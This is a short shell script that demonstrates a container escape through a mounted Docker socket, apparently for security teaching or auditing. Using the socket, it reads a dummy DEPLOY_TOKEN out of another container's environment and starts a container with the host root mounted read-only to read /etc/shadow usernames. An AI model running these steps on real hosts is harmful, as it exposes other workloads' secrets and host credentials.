#!/bin/sh
# Shows why mounting /var/run/docker.sock into a job is root on the host.
# Harmless: everything is read-only and every container is --rm with a w2b2- name.
set -eu
docker run -d --rm --name w2b2-otherjob -e DEPLOY_TOKEN=not-a-real-token-123 debian:trixie-slim sleep 60 >/dev/null

docker run --rm --name w2b2-job -v /var/run/docker.sock:/var/run/docker.sock \
  --entrypoint sh docker:29.10.0-dind -c '
  echo "== containers this job can see on the host:"; docker ps -q | wc -l
  echo "== another job'\''s environment:"
  docker inspect w2b2-otherjob --format "{{range .Config.Env}}{{println .}}{{end}}" | grep TOKEN
  echo "== a sibling container with the host root mounted (read-only here):"
  docker run --rm --name w2b2-escape -v /:/host:ro debian:trixie-slim sh -c \
    "id; grep PRETTY /host/etc/os-release; cut -d: -f1 /host/etc/shadow | head -3"
'
docker rm -f w2b2-otherjob >/dev/null
